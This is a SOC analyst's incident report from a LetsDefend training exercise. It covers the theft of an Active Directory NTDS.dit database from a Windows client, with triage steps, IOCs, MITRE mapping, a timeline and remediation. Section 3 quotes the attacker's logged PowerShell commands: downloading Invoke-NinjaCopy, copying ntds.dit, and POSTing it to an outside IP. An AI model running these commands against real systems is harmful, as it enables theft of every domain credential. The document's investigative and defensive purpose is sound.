# SOC314 - Unauthorized Access to NTDS.dit - Incident Report

**Analyst:** Stevan Mrkšić · **Platform:** LetsDefend · **Alert:** SOC314 · **EventID:** 292 · **Date:** 2024-08-23

| Field | Value |
|---|---|
| Rule | Unauthorized Access to NTDS.dit File Detected |
| Severity | High → Critical (reassessed) |
| Host | Paul · 172.16.17.223 · Windows 10 (client, not a Domain Controller) · Domain: LetsDefend |
| EDR Action | Allowed |
| Alert time | 2024-08-23 12:19 PM |
| **Verdict** | **True Positive - NTDS.dit exfiltrated; all domain credentials treated as compromised** |

---

## 1. Alert summary

PowerShell on host Paul downloaded `Invoke-NinjaCopy.ps1` (PowerSploit / Empire) from GitHub and ran it against `C:\Windows\NTDS\ntds.dit` with `C:\temp\ntds.dit` as the local destination. `C:\temp\ntds.dit` was then uploaded to an attacker-controlled server via HTTPS POST. Paul is a Windows 10 client, not a Domain Controller; how a domain database reached this host was not observed. All domain credentials are treated as compromised.

---

## 2. Triage questions

1. Is this a planned red team or pentest exercise?
2. Which process chain spawned PowerShell - is the parent process legitimate?
3. What is the hash of `Invoke-NinjaCopy.ps1` and how does it score on VT?
4. Was `ntds.dit` successfully exfiltrated, or only copied locally?
5. What post-exfiltration actions are required to invalidate stolen hashes?

---

## 3. Investigation

**3.1 Suspicious process chain**

Endpoint telemetry shows:

```
RuntimeBroker.exe → powershell.exe → (script execution)
```

`RuntimeBroker.exe` is not a normal parent for PowerShell. This suggests process injection or use of RuntimeBroker as a launcher.

**3.2 Invoke-NinjaCopy download**

At 12:19:07 PM, PowerShell ScriptBlock logging (EID 4104) recorded the download of `Invoke-NinjaCopy.ps1` from the PowerSploit GitHub repository:

```powershell
Invoke-WebRequest -Uri "hxxps://raw.githubusercontent[.]com/PowerShellMafia/PowerSploit/master/Exfiltration/Invoke-NinjaCopy.ps1" -OutFile "C:\temp\Invoke-NinjaCopy.ps1"
```

**Invoke-NinjaCopy.ps1 SHA256:** `975803E4B80DB0C3B3C8A1E8074DA3F5A5C77C710CBF96DE38CAF9744DD76C9B`
VirusTotal: 38/65 malicious - popular threat label `trojan.powersploit/powershell`; threat categories: trojan, hacktool; family labels: powersploit, powershell, androdrp.

`C:\temp\Invoke-NinjaCopy.ps1` (434 KB) was present at investigation time, last modified 12:19 PM.

**3.3 NTDS.dit copy attempt via Direct Volume Access**

At 12:19:47 PM, the process log and EID 4104 record the alert-triggering command (PID 6796, parent `RuntimeBroker.exe`):

```powershell
.\Invoke-NinjaCopy.ps1 -Path "C:\Windows\NTDS\ntds.dit" -LocalDestination "C:\temp\ntds.dit"
```

Invoke-NinjaCopy does not use Volume Shadow Copy. It opens a read handle to the volume (`\\.\C:`), parses NTFS itself and reads the file from disk, bypassing the file lock, DACLs/SACLs and file-system monitoring (T1006).

**Host/path discrepancy.** Paul is a Windows 10 client (Endpoint Security: OS Windows 10, Client/Server: Client). `C:\Windows\NTDS\ntds.dit` exists only on a DC, and the command has no `-ComputerName` parameter, so it targets Paul's own C: volume. A `ntds.dit` file (10,256 KB) was still present in `C:\temp\`, last modified 11:40 AM - 39 minutes before Invoke-NinjaCopy was downloaded. Invoke-NinjaCopy writes the copy with the current time, so the 12:19:47 run would have stamped it 12:19 PM. The 12:19:47 run therefore did not create the uploaded file and most likely failed. How the database reached Paul was not observed; earlier access to the DC is assumed.

**3.4 Exfiltration confirmed**

At 12:20:19 PM, EID 4104 records the upload of `C:\temp\ntds.dit` (same process, PID 6796):

```powershell
Invoke-WebRequest -Uri "hxxps://185.107.56[.]72:8000/upload" -Method Post -InFile "C:\temp\ntds.dit" -ContentType "multipart/form-data"
```

Firewall logs show two outbound connections from Paul (172.16.17.223) in this window:
- 12:19 PM: → 185.199.111[.]133:443 - GitHub raw-content CDN (`raw.githubusercontent[.]com`), the Invoke-NinjaCopy.ps1 download. Not C2.
- 12:20 PM: → 185.107.56[.]72:443 - the exfiltration upload.

**Port discrepancy.** The command specifies port 8000, the firewall logged port 443 for the same IP in the same minute. Reason unknown. Most likely the same upload, so block the IP, not a single port.

---

## 4. IOCs

| Type | Value | Notes |
|---|---|---|
| SHA256 | 975803E4B80DB0C3B3C8A1E8074DA3F5A5C77C710CBF96DE38CAF9744DD76C9B | Invoke-NinjaCopy.ps1 - 38/65 VT malicious |
| IPv4 | 185.107.56[.]72 | Exfil receiver (POST /upload); firewall logged port 443, command used 8000 |
| URL | hxxps://185.107.56[.]72:8000/upload | NTDS.dit exfiltration endpoint |
| URL | hxxps://raw.githubusercontent[.]com/PowerShellMafia/PowerSploit/master/Exfiltration/Invoke-NinjaCopy.ps1 | Script download source |
| IPv4 | 185.199.111[.]133 | GitHub raw-content CDN - script download at 12:19; context only, do not block |
| File | C:\temp\Invoke-NinjaCopy.ps1 | 434 KB; last modified 12:19 PM |
| File | C:\temp\ntds.dit | 10,256 KB; last modified 11:40 AM |
| Host | Paul / 172.16.17.223 | Compromised host |

---

## 5. MITRE ATT&CK

| Tactic | Technique | Notes |
|---|---|---|
| Execution | T1059.001 - Command and Scripting Interpreter: PowerShell | Download, copy and exfil via PowerShell *(PDF lists T1059)* |
| Defense Evasion | T1006 - Direct Volume Access | Invoke-NinjaCopy raw volume read; attempted, most likely failed (no NTDS on a client) |
| Credential Access | T1003.003 - OS Credential Dumping: NTDS | ntds.dit copy staged in `C:\temp` and exfiltrated *(PDF lists T1003)* |
| Command & Control | T1105 - Ingress Tool Transfer | Invoke-NinjaCopy.ps1 downloaded from GitHub |
| Exfiltration | T1048.002 - Exfiltration Over Alternative Protocol: Exfiltration Over Asymmetric Encrypted Non-C2 Protocol | ntds.dit POSTed over HTTPS to 185.107.56[.]72:8000/upload; no C2 channel observed *(PDF lists T1041 - corrected)* |

---

## 6. Timeline

| Time | Event |
|---|---|
| 2024-08-23 11:40 AM | Last-modified time of `C:\temp\ntds.dit` - before any logged attacker action on Paul |
| 12:19:07 PM | EID 4104: Invoke-NinjaCopy.ps1 downloaded to `C:\temp\` via `Invoke-WebRequest` |
| 12:19 PM | Firewall: Paul → 185.199.111[.]133:443 (GitHub raw content) |
| 12:19:47 PM | Invoke-NinjaCopy executed against `C:\Windows\NTDS\ntds.dit` (PID 6796, parent RuntimeBroker.exe) |
| 12:19 PM | SOC314 alert fires |
| 12:20:19 PM | EID 4104: `C:\temp\ntds.dit` POSTed to hxxps://185.107.56[.]72:8000/upload |
| 12:20 PM | Firewall: Paul → 185.107.56[.]72:443 (port differs from the command) |

---

## 7. Verdict

**True Positive - NTDS.dit exfiltrated.**

A copy of `ntds.dit` staged on Paul was uploaded to 185.107.56[.]72. Paul is not a Domain Controller, so the DC is treated as compromised as well. The file holds the NTLM hashes of every domain account, including `krbtgt`. The hashes are encrypted with a key from the DC's SYSTEM hive. No copy of that hive was observed, but whoever copied the database from the DC could also have taken it, so the hashes are treated as exposed. Exposed hashes allow:
- Pass-the-Hash against domain resources
- Offline hash cracking
- Kerberos Golden Tickets using the `krbtgt` hash

Severity raised to Critical - treated as full domain compromise.

---

## 8. Containment & escalation

**Immediate:**
- Isolate Paul (172.16.17.223).
- Block 185.107.56[.]72 at the perimeter firewall on all ports. Do not block 185.199.111[.]133 (shared GitHub infrastructure).

**Escalate to L2 / IR** - full-domain credential compromise.

**Critical remediation - krbtgt double reset (Golden Ticket mitigation):**

One reset is not enough, the domain keeps the previous hash.

```powershell
# Reset krbtgt password - ROUND 1
Set-ADAccountPassword -Identity krbtgt -NewPassword (ConvertTo-SecureString -AsPlainText "ComplexPassword1!" -Force) -Reset

# Wait until all DCs have replicated and the longest ticket lifetime has passed (10 hours by default)
# Then reset again - ROUND 2 (this invalidates any tickets signed with the old hash)
Set-ADAccountPassword -Identity krbtgt -NewPassword (ConvertTo-SecureString -AsPlainText "ComplexPassword2!" -Force) -Reset
```

**Full domain credential rotation:**
- Reset all privileged domain accounts (Domain Admins, Enterprise Admins, Schema Admins, service accounts).
- Reset all user account passwords.
- Rotate all service account passwords and recreate any keytab files made from them (ktpass).

**Eradication:**
- Remove `C:\temp\Invoke-NinjaCopy.ps1` and `C:\temp\ntds.dit` from Paul.
- Audit the Domain Controller for direct compromise and find how the database reached Paul (file last modified 11:40 AM, before the 12:19:07 PM download).
- Enable PowerShell ScriptBlock Logging (EventID 4104) and Constrained Language Mode across the domain.

**Detection hardening:**
- Alert on raw volume reads by non-system processes (Sysmon EID 9 - RawAccessRead) and on any `ntds.dit` or `SYSTEM` hive copy created outside its normal path (Sysmon EID 11), including VSS-based copies (`vssadmin`, `ntdsutil`).
- Restrict PowerShell execution policy and log `Invoke-WebRequest` / `Invoke-RestMethod` calls.

---

*Report part of LetsDefend SOC Analyst L2 portfolio. Analyst: Stevan Mrkšić | GitHub: slim92code*
